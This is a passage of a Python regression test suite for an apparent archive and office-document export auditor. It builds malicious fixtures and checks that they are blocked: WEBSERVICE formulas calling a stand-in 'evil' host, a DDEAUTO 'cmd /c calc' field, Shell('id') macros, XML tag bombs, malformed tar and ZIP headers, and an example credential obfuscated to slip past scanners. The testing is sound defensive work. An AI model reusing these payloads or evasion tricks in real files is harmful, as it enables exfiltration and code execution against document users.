    """Opus 5.6 v8 regressions (H-1..H-5, M-1..M-5, L-1..L-5) driven directly through `export` / `_inspect_tar_gz`."""
    import io
    import struct
    import tarfile
    import zipfile
    import zlib

    from sandbox_mcp.export_checks import archive_audit, payload_scan, tar_headers, workspace_archives
    from sandbox_mcp.office.zip_files import checking

    h1_buf = io.BytesIO()
    with zipfile.ZipFile(h1_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="xml" ContentType="application/xml"/>'
            '<Default Extension="svg" ContentType="image/svg+xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/media/a%20b.svg" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/workbook.xml",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" '
            'xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">'
            '<sheets><sheet name="S1" sheetId="1" r:id="rId1"/></sheets></workbook>',
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="media/a%20b.svg"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/media/a%20b.svg",
            '<?xml version="1.0" encoding="UTF-8"?>'
            '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            '<sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil/x")</f></c></row></sheetData></worksheet>',
        )
    assert archive_audit._audit_exported_archive(h1_buf.getvalue(), True) is not None

    for bomb_xml in (
        b"<worksheet><!-- <![CDATA[ " + b"x" * 1000 + b" --><c " + b'a0=">" ' * 30_000 + b"/></worksheet>",
        b"<worksheet><![CDATA[ <!-- " + b"x" * 1000 + b" ]]><c " + b'a0=">" ' * 30_000 + b"/></worksheet>",
        b'<?xml version="1.0"' + b" " * 350 + b'encoding="UTF-7"?><worksheet/>',
    ):
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=zipfile.ZIP_STORED) as zf:
            zf.writestr("[Content_Types].xml", "<Types/>")
            zf.writestr("xl/worksheets/sheet1.xml", bomb_xml)
        assert archive_audit._audit_exported_archive(zb.getvalue(), True) is not None

    big_comment_xml = b"<worksheet><!-- " + (b"a < b " * 25_000) + b" --><sheetData/></worksheet>"
    zb_ok = io.BytesIO()
    with zipfile.ZipFile(zb_ok, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", "<Types/>")
        zf.writestr("xl/worksheets/sheet1.xml", big_comment_xml)
    assert archive_audit._audit_exported_archive(zb_ok.getvalue(), True) is None

    def _pax_rec(k: str, v: str) -> bytes:
        body = f"{k}={v}\n".encode()
        n = len(body) + 1
        while True:
            tot = len(str(n)) + n
            if len(str(tot)) + n == tot:
                return f"{tot} ".encode() + body
            n = tot - len(body)

    for pax_bytes, is_global in (
        (_pax_rec("size", "1024") + _pax_rec("size", "0"), False),
        (_pax_rec("comment", "hi\n10 size=9999\n"), False),
        (_pax_rec("size", "0"), True),
    ):
        tb = io.BytesIO()
        ti = tarfile.TarInfo("PaxHeader")
        ti.type = tarfile.XGLTYPE if is_global else tarfile.XHDTYPE
        ti.size = len(pax_bytes)
        tb.write(ti.tobuf(format=tarfile.PAX_FORMAT))
        tb.write(pax_bytes + b"\x00" * ((-len(pax_bytes)) % 512))
        ti2 = tarfile.TarInfo("a.txt")
        ti2.size = 2
        tb.write(ti2.tobuf(format=tarfile.PAX_FORMAT))
        tb.write(b"hi" + b"\x00" * 510 + b"\x00" * 1024)
        if is_global or b"size=0" in pax_bytes:
            assert payload_scan._scan_payload(tb.getvalue()) is not None
        else:
            assert (
                tar_headers._precheck_tar_bytes(tb.getvalue(), max_entries=100, max_entry_bytes=10_000)
                is None
            )

    b_z = io.BytesIO()
    with zipfile.ZipFile(b_z, "w") as zf:
        zf.writestr("a.txt", "ok")
        zf.writestr("b.txt", "ok")
    raw_z = bytearray(b_z.getvalue())
    eocd_at = raw_z.rfind(b"PK\x05\x06")
    struct.pack_into("<HH", raw_z, eocd_at + 8, 1, 1)
    with pytest.raises(ValueError, match="central directory"):
        checking.validate_zip_pre_open(bytes(raw_z), max_entries=100)

    secret_payload = b"hello world AKIAIOSFODNN7EXAMPLE"
    comp = zlib.compressobj(9, zlib.DEFLATED, -zlib.MAX_WBITS)
    cdata = comp.compress(secret_payload) + comp.flush()
    crc5 = zlib.crc32(secret_payload[:5]) & 0xFFFFFFFF
    fn = b"a.txt"
    lfh = struct.pack("<4sHHHHHIIIHH", b"PK\x03\x04", 20, 0, 8, 0, 0, crc5, len(cdata), 5, len(fn), 0) + fn
    cd = (
        struct.pack(
            "<4sHHHHHHIIIHHHHHII",
            b"PK\x01\x02",
            20,
            20,
            0,
            8,
            0,
            0,
            crc5,
            len(cdata),
            5,
            len(fn),
            0,
            0,
            0,
            0,
            0,
            0,
        )
        + fn
    )
    eocd_m2 = struct.pack("<4sHHHHIIH", b"PK\x05\x06", 0, 0, 1, 1, len(cd), len(lfh) + len(cdata), 0)
    blk_m2 = payload_scan._scan_payload(lfh + cdata + cd + eocd_m2)
    assert blk_m2 is not None and "credential" in blk_m2.lower(), (
        f"M-2 ZIP truncated file_size bypassed: {blk_m2}"
    )

    st_uname = io.BytesIO()
    with tarfile.open(fileobj=st_uname, mode="w:gz") as tf:
        ti = tarfile.TarInfo("ok.txt")
        ti.uname = "AKIAIOSFODNN7EXAMPLE"
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    blk_u, _, _ = workspace_archives._inspect_tar_gz(st_uname.getvalue())
    assert blk_u is not None and "credential" in blk_u.lower()
    st_ok = io.BytesIO()
    with tarfile.open(fileobj=st_ok, mode="w:gz") as tf:
        ti = tarfile.TarInfo("ok.txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    blk_tr, _, _ = workspace_archives._inspect_tar_gz(st_ok.getvalue() + b"AKIAIOSFODNN7EXAMPLE")
    assert blk_tr is not None

    for m3_blob in (
        b'AKIAIOSF<b title="a<b>c">ODNN7EXAMPLE',
        b"AKIAIOSF<![CDATA[ODNN7EXAMPLE]]>",
        b"AKIAIOSF<?pi a>b ?>ODNN7EXAMPLE",
        b"x" * (262_144 - 9) + b"AKIAIOSF<!-- c -->ODNN7EXAMPLE",
        b"x" * (262_144 - 11) + b"AKIAIOSF<!-- c -->ODNN7EXAMPLE",
        b"x" * (262_144 - 1) + b"<b/>" + b"y",
    ):
        res_m3 = payload_scan._scan_payload(m3_blob)
        if b"AKIA" in m3_blob:
            assert res_m3 is not None and "credential" in res_m3.lower(), f"M-3 missed: {m3_blob[:60]!r}"
    assert payload_scan._scan_payload(b"&#" + b"9" * 5000 + b";") is None

    def _make_ods(body: str) -> bytes:
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr(
                "META-INF/manifest.xml",
                '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
            )
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
                'xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0" '
                'xmlns:xlink="http://www.w3.org/1999/xlink" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
                f"<office:body><office:spreadsheet>{body}</office:spreadsheet></office:body></office:document-content>",
            )
        return ob.getvalue()

    for evil_ods_body in (
        '<calcext:conditional-formats><calcext:conditional-format><calcext:condition calcext:value="formula-is(WEBSERVICE(&quot;http://evil&quot;))"/></calcext:conditional-format></calcext:conditional-formats>',
        "<table:database-source-sql/>",
        '<draw:image xlink:href="//evil/share/img.png"/>',
    ):
        assert archive_audit._audit_exported_archive(_make_ods(evil_ods_body), True) is not None

    fods_evil = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
        b'<office:body><office:spreadsheet><table:table table:name="S1"><table:table-row>'
        b'<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil&quot;)"/>'
        b"</table:table-row></table:table></office:spreadsheet></office:body></office:document>"
    )
    assert archive_audit._audit_exported_archive(fods_evil, True) is not None

    good_ods = _make_ods(
        '<table:content-validations><table:content-validation table:name="v1" table:condition="of:cell-content-is-in-list(&quot;A#1&quot;;&quot;B#2&quot;)"/></table:content-validations>'
        '<table:table table:name="Sheet-1">'
        '<draw:enhanced-geometry draw:formula="?f0 + 10"/>'
        "<table:table-row>"
        '<table:table-cell table:formula="of:=SUM(MyRange)"/>'
        '<table:table-cell table:formula="of:=COM.MICROSOFT.XLOOKUP([.A1];[$Sheet-1.A1:.A5];[$Sheet-1.B1:.B5])"/>'
        '<table:table-cell table:formula="of:=SUM({1;2|3;4})"/>'
        '<table:table-cell table:formula="of:=[#REF!]+1"/>'
        "</table:table-row></table:table>"
        '<table:named-expressions><table:named-range table:name="MyRange" table:cell-range-address="$Sheet-1.$A$1:.$A$5"/></table:named-expressions>'
    )
    assert archive_audit._audit_exported_archive(good_ods, True) is None


async def test_v9_audit_utf16_zip64_deflate_odf_docx_math_snapshot_and_markup() -> None:
    """Opus 5.6 v9 regressions (H-1, M-1..M-7, L-1..L-5) driven directly through `office` and `server`."""
    import gzip
    import io
    import struct
    import tarfile
    import zipfile

    from sandbox_mcp.export_checks import archive_audit, payload_scan, tar_headers, workspace_archives
    from sandbox_mcp.office.audit import xml_guard
    from sandbox_mcp.office.zip_files import end_record

    u16_payload = (
        '<?xml version="1.0" encoding="UTF-16"?><worksheet>'
        + "\u213c\u2d2d"
        + "<c "
        + " ".join(f'a{i}=""' for i in range(25_000))
        + "/></worksheet>"
    ).encode("utf-16")
    g_u16 = xml_guard._SafeXmlGuardStream(io.BytesIO(u16_payload))
    with pytest.raises(ValueError, match="oversized XML tag"):
        while g_u16.read(65_536):
            pass
    ok_u16 = '<?xml version="1.0" encoding="UTF-16"?><worksheet><sheetData/></worksheet>'.encode("utf-16")
    g_ok = xml_guard._SafeXmlGuardStream(io.BytesIO(ok_u16))
    assert b"".join(iter(lambda: g_ok.read(65_536), b"")) == ok_u16

    zb = io.BytesIO()
    with zipfile.ZipFile(zb, "w") as zf:
        zf.writestr("clean.txt", "hello")
    raw_z = zb.getvalue()
    eocd_pos = raw_z.rfind(b"PK\x05\x06")
    z64_eocd = struct.pack("<IQHHIIQQQQ", 0x06064B50, 44, 45, 45, 0, 0, 1, 1, 10, 0)
    z64_loc = struct.pack("<IIQI", 0x07064B50, 0, eocd_pos, 1)
    poly_z64 = raw_z[:eocd_pos] + z64_eocd + z64_loc + raw_z[eocd_pos:]
    assert end_record.find_zip_eocd(poly_z64) is None

    csv_buf = io.BytesIO()
    with tarfile.open(fileobj=csv_buf, mode="w:gz") as tf:
        big_csv = (b"2024-01-01,0.0,0.0,0.0,0.0,0.0,0.0,0.0\n") * 45_000
        ti = tarfile.TarInfo("matrix.csv")
        ti.size = len(big_csv)
        tf.addfile(ti, io.BytesIO(big_csv))
    assert workspace_archives._scan_tar_gz(csv_buf.getvalue()) is None

    z_m4 = io.BytesIO()
    with zipfile.ZipFile(z_m4, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("empty.txt", b"")
        zf.writestr("zeros_262165.bin", b"\x00" * 262_165)
        zf.writestr("zeros_262300.bin", b"\x00" * 262_300)
    assert payload_scan._scan_payload(z_m4.getvalue()) is None
    with zipfile.ZipFile(io.BytesIO(z_m4.getvalue()), "r") as zf:
        empty_info = zf.getinfo("empty.txt")
    fn_b = b"empty.xml"
    lfh = struct.pack("<IHHHHHIIIHH", 0x04034B50, 20, 0, 8, 0, 0, 0, 0, 0, len(fn_b), 0) + fn_b
    cd = (
        struct.pack(
            "<IHHHHHHIIIHHHHHII", 0x02014B50, 20, 20, 0, 8, 0, 0, 0, 0, 0, len(fn_b), 0, 0, 0, 0, 0, 0
        )
        + fn_b
    )
    eocd = struct.pack("<IHHHHIIH", 0x06054B50, 0, 0, 1, 1, len(cd), len(lfh), 0)
    zero_raw_zip = lfh + cd + eocd
    assert payload_scan._scan_payload(zero_raw_zip) is None
    assert empty_info.file_size == 0

    ods_real = io.BytesIO()
    with zipfile.ZipFile(ods_real, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr("Configurations2/accelerator/current.xml", b"")
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
            'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
            "<office:body><office:spreadsheet>"
            "<calcext:conditional-formats><calcext:conditional-format>"
            '<calcext:condition calcext:value="between(1,5)"/>'
            '<calcext:condition calcext:value="begins-with(&quot;a&quot;)"/>'
            '<calcext:condition calcext:value="contains-text(&quot;x&quot;)"/>'
            '<calcext:condition calcext:value="top-elements(5)"/>'
            "</calcext:conditional-format></calcext:conditional-formats>"
            '<table:table table:name="S1"><table:table-row>'
            '<table:table-cell table:formula="of:=FORMULA([.A1])"/>'
            '<table:table-cell table:formula="of:=EASTERSUNDAY(2025)"/>'
            "</table:table-row></table:table>"
            "</office:spreadsheet></office:body></office:document-content>",
        )
    assert archive_audit._audit_exported_archive(ods_real.getvalue(), True) is None

    fods_stub_ok = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" '
        b'xmlns:ooo="http://openoffice.org/2004/office">'
        b'<office:scripts><office:script script:language="ooo:Basic">'
        b'<ooo:libraries><ooo:library-embedded ooo:name="Standard"/></ooo:libraries>'
        b"</office:script></office:scripts>"
        b"<office:body><office:spreadsheet/></office:body></office:document>"
    )
    assert archive_audit._audit_exported_archive(fods_stub_ok, True) is None
    fods_macro_evil = fods_stub_ok.replace(
        b'<ooo:library-embedded ooo:name="Standard"/>',
        b'<ooo:library-embedded ooo:name="Standard"><ooo:module ooo:name="M1"><ooo:source-code>Shell("id")</ooo:source-code></ooo:module></ooo:library-embedded>',
    )
    assert archive_audit._audit_exported_archive(fods_macro_evil, True) is not None

    for evil_odf_frag in (
        "<calcext:conditional-formats><calcext:conditional-format><calcext:condition calcext:value=\"of:cell-content()=['a&quot;b'.A1]&amp;WEBSERVICE([.B1]&amp;&quot;&quot;)\"/></calcext:conditional-format></calcext:conditional-formats>",
        '<form:image xmlns:form="urn:oasis:names:tc:opendocument:xmlns:form:1.0" form:image-data="http://evil/x.png"/>',
        '<draw:applet xmlns:draw="urn:oasis:names:tc:opendocument:xmlns:drawing:1.0"/>',
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr(
                "META-INF/manifest.xml",
                '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
            )
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
                'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
                'xmlns:calcext="urn:org:documentfoundation:names:experimental:calc:xmlns:calcext:1.0">'
                f"<office:body><office:spreadsheet>{evil_odf_frag}</office:spreadsheet></office:body></office:document-content>",
            )
        assert archive_audit._audit_exported_archive(ob.getvalue(), True) is not None

    docx_math = io.BytesIO()
    with zipfile.ZipFile(docx_math, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
            "</Relationships>",
        )
        math_runs = "".join(
            '<m:r><w:rPr><w:b/><w:i/><w:u/><w:sz w:val="20"/></w:rPr><m:t>x</m:t></m:r>' for _ in range(10)
        )
        zf.writestr(
            "word/document.xml",
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" '
            'xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math">'
            f"<w:body><w:p><m:oMath><m:f><m:num>{math_runs}</m:num><m:den><m:r><m:t>y</m:t></m:r></m:den></m:f></m:oMath></w:p></w:body></w:document>",
        )
    assert archive_audit._audit_exported_archive(docx_math.getvalue(), True) is None

    docx_hdr_svg = io.BytesIO()
    with zipfile.ZipFile(docx_hdr_svg, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Default Extension="svg" ContentType="image/svg+xml"/>'
            '<Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "word/_rels/document.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/header" Target="header1.svg"/>'
            "</Relationships>",
        )
        zf.writestr(
            "word/document.xml",
            '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>',
        )
        zf.writestr(
            "word/header1.svg",
            '<w:hdr xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
            '<w:p><w:fldSimple w:instr="DDEAUTO cmd /c calc"/></w:p></w:hdr>',
        )
    assert archive_audit._audit_exported_archive(docx_hdr_svg.getvalue(), True) is not None

    bad_pax_len_err, _ = tar_headers._parse_pax_records(
        b"9" * 5000 + b" x=1\n", is_global=False, max_entry_bytes=10_000_000
    )
    assert bad_pax_len_err is not None
    bad_pax_sz_err, _ = tar_headers._parse_pax_records(
        b"5009 size=" + b"9" * 5000 + b"\n", is_global=False, max_entry_bytes=10_000_000
    )
    assert bad_pax_sz_err is not None
    assert payload_scan._scan_payload(b'<?xml version="1.0" encoding="undefined"?><a/>') is None
    assert payload_scan._scan_payload(b'<?xml version="1.0" encoding="idna"?><a/>') is None
    assert payload_scan._scan_payload(gzip.compress(b'<?xml version="1.0" encoding="idna"?><a/>')) is None

    assert "credential" in (payload_scan._scan_payload(b'AKIAIOSF<b title="<a">ODNN7EXAMPLE" >') or "")


def test_v10_audit_utf16_zip64_charrefs_odf_and_attr_formulas(tmp_path: Path) -> None:
    """Opus 5.6 v10 regressions (H-1, M-1..M-6, L-1..L-6):
    - H-1: 4-byte XML Appendix F UTF-16 detection catches `<?a \\u0100*60?>` tag bombs & DOCTYPE in O(1) RAM
    - M-1: Valid ZIP64 archives without 0xFFFF sentinels (`zip -` / `bsdtar --options zip:zip64`) pass when fields agree
    - M-2: Zero-padded hex/dec charrefs (`&#x0000000041;`, `&#000000065;`) decode & catch credentials
    - M-3: ODF `<table:named-range>` enforces `_MAX_DEFINED_NAMES` cap in O(1) RAM
    - M-4: Flat ODF (`.fods`/`.fodt`/`.fodp`) audited inside `.zip`, `.gz`, `.xml`, and direct export
    - M-5: Ordinary Writer (`ooow:Figure+1`, `ooow:<A1>+<B1>`) and Impress (`anim:formula`, `next-page`) pass
    - M-6: Attribute-held formulas (`calcext:color-scale-entry`, `<cfvo type="formula">`, pivot `cacheField`/`calculatedItem`) blocked
    - L-1..L-6: newline `<a` bypass, snapshot tar-header budget & nested compressible CSV, ODF SVG, safe functions, `[a"b.A1]`."""
    import gzip
    import io
    import struct
    import tarfile
    import zipfile

    from sandbox_mcp.export_checks import archive_audit, payload_scan, workspace_archives
    from sandbox_mcp.office.audit import flat_odf, xml_guard
    from sandbox_mcp.office.formulas import safety
    from sandbox_mcp.office.zip_files import checking, end_record

    u16_doctype = ("<?a " + "\u0100" * 60 + "?><!DOCTYPE x><worksheet/>").encode("utf-16-le")
    with pytest.raises(ValueError, match="DOCTYPE"):
        g = xml_guard._SafeXmlGuardStream(io.BytesIO(u16_doctype))
        while g.read(65_536):
            pass
    u16_bomb = (
        "<?a "
        + "\u0100" * 60
        + '?><worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><c '
        + " ".join(f'a{i}=""' for i in range(40_000))
        + "/></worksheet>"
    ).encode("utf-16-le")
    with pytest.raises(ValueError, match="oversized XML tag"):
        g = xml_guard._SafeXmlGuardStream(io.BytesIO(u16_bomb))
        while g.read(65_536):
            pass

    base_z = io.BytesIO()
    with zipfile.ZipFile(base_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("a.csv", "k,v\n1,2\n")
    raw_z = base_z.getvalue()
    eocd_pos = raw_z.rfind(b"PK\x05\x06")
    _disk, _cd_disk, ed, et, cd_sz, cd_off, _clen = struct.unpack_from("<HHHHIIH", raw_z, eocd_pos + 4)
    z64_off = cd_off + cd_sz
    z64_eocd = struct.pack("<IQHHIIQQQQ", 0x06064B50, 44, 45, 45, 0, 0, ed, et, cd_sz, cd_off)
    z64_loc = struct.pack("<IIQI", 0x07064B50, 0, z64_off, 1)
    valid_z64 = raw_z[:eocd_pos] + z64_eocd + z64_loc + raw_z[eocd_pos:]
    assert end_record.find_zip_eocd(valid_z64) is not None
    checking.validate_office_input_bounds(valid_z64)
    assert payload_scan._scan_payload(valid_z64) is None
    assert archive_audit._audit_exported_archive(valid_z64, False) is None
    bad_z64_eocd = struct.pack("<IQHHIIQQQQ", 0x06064B50, 44, 45, 45, 0, 0, 0, 0, cd_sz, cd_off)
    bad_z64 = raw_z[:eocd_pos] + bad_z64_eocd + z64_loc + raw_z[eocd_pos:]
    assert end_record.find_zip_eocd(bad_z64) is None

    for secret_payload in (
        b"&#x0000000041;KIAIOSFODNN7EXAMPLE",
        b"&#000000065;KIAIOSFODNN7EXAMPLE",
        b"&#" + b"0" * 100 + b"65;KIAIOSFODNN7EXAMPLE",
        b'AKIAIOSF<b title="\n<a">ODNN7EXAMPLE" >',
    ):
        assert "credential" in (payload_scan._scan_payload(secret_payload) or ""), (
            f"missed: {secret_payload!r}"
        )

    many_nr = (
        '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
        "<office:body><office:spreadsheet><table:named-expressions>"
        + "".join(
            f'<table:named-range table:name="N{i}" table:cell-range-address="$S.$A$1"/>' for i in range(5_100)
        )
        + "</table:named-expressions></office:spreadsheet></office:body></office:document-content>"
    )
    nr_buf = io.BytesIO()
    with zipfile.ZipFile(nr_buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr("content.xml", many_nr)
    assert archive_audit._audit_exported_archive(nr_buf.getvalue(), True) is not None

    evil_fods = (
        b'<?xml version="1.0" encoding="UTF-8"?>'
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0" '
        b'office:mimetype="application/vnd.oasis.opendocument.spreadsheet">'
        b'<office:body><office:spreadsheet><table:table table:name="S"><table:table-row>'
        b'<table:table-cell table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/>'
        b"</table:table-row></table:table></office:spreadsheet></office:body></office:document>"
    )
    assert flat_odf.looks_like_flat_odf_bytes(evil_fods)
    assert archive_audit._audit_exported_archive(evil_fods, False) is not None
    assert archive_audit._audit_exported_archive(gzip.compress(evil_fods), False) is not None
    z_fods = io.BytesIO()
    with zipfile.ZipFile(z_fods, "w") as zf:
        zf.writestr("report.xml", evil_fods)
    assert archive_audit._audit_exported_archive(z_fods.getvalue(), False) is not None
    evil_fodt = (
        b'<office:document xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
        b'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0" '
        b'xmlns:ooo="http://openoffice.org/2004/office" '
        b'office:mimetype="application/vnd.oasis.opendocument.text">'
        b'<office:scripts><office:script script:language="ooo:Basic">'
        b'<ooo:libraries><ooo:library-embedded ooo:name="Standard">'
        b'<ooo:module ooo:name="M1"><ooo:source-code>Shell("id")</ooo:source-code></ooo:module>'
        b"</ooo:library-embedded></ooo:libraries></office:script></office:scripts>"
        b"<office:body><office:text/></office:body></office:document>"
    )
    assert archive_audit._audit_exported_archive(evil_fodt, True) is not None

    odt_buf = io.BytesIO()
    with zipfile.ZipFile(odt_buf, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.text")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:text="urn:oasis:names:tc:opendocument:xmlns:text:1.0" '
            'xmlns:table="urn:oasis:names:tc:opendocument:xmlns:table:1.0">'
            "<office:body><office:text>"
            '<text:p>Figure <text:sequence text:name="Figure" text:formula="ooow:Figure+1">1</text:sequence></text:p>'
            '<table:table table:name="T1"><table:table-row>'
            '<table:table-cell table:formula="ooow:&lt;A1&gt;+&lt;B1&gt;"/>'
            "</table:table-row></table:table>"
            "</office:text></office:body></office:document-content>",
        )
        zf.writestr(
            "Pictures/chart.svg",
            '<!DOCTYPE svg PUBLIC "-//W3C//DTD SVG 1.1//EN" "http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd"><svg/>',
        )
    assert archive_audit._audit_exported_archive(odt_buf.getvalue(), True) is None

    odp_buf = io.BytesIO()
    with zipfile.ZipFile(odp_buf, "w") as zf:
        zf.writestr("mimetype", "application/vnd.oasis.opendocument.presentation")
        zf.writestr(
            "META-INF/manifest.xml",
            '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
        )
        zf.writestr(
            "content.xml",
            '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
            'xmlns:anim="urn:oasis:names:tc:opendocument:xmlns:animation:1.0" '
            'xmlns:presentation="urn:oasis:names:tc:opendocument:xmlns:presentation:1.0" '
            'xmlns:script="urn:oasis:names:tc:opendocument:xmlns:script:1.0">'
            "<office:body><office:presentation>"
            '<anim:animate anim:formula="width*sin(2.5*pi*$)"/>'
            '<presentation:event-listener script:event-name="dom:click" presentation:action="next-page"/>'
            "</office:presentation></office:body></office:document-content>",
        )
    assert archive_audit._audit_exported_archive(odp_buf.getvalue(), True) is None

    for bad_odf_frag in (
        '<calcext:color-scale-entry calcext:type="formula" calcext:value="of:=WEBSERVICE(&quot;http://evil/&quot;)"/>',
        '<calcext:formatting-entry calcext:type="formula" calcext:value="WEBSERVICE(&quot;http://evil/&quot;)"/>',
        '<calcext:condition calcext:value="cell-content()=[a&quot;b.A1]&amp;WEBSERVICE([.B1]&amp;&quot;&quot;)"/>',
    ):
        ob = io.BytesIO()
        with zipfile.ZipFile(ob, "w") as zf:
            zf.writestr("mimetype", "application/vnd.oasis.opendocument.spreadsheet")
            zf.writestr(
                "META-INF/manifest.xml",
                '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>',
            )
            zf.writestr(
                "content.xml",
                '<office:document-content xmlns:office="urn:oasis:names:tc:opendocument:xmlns:office:1.0" '
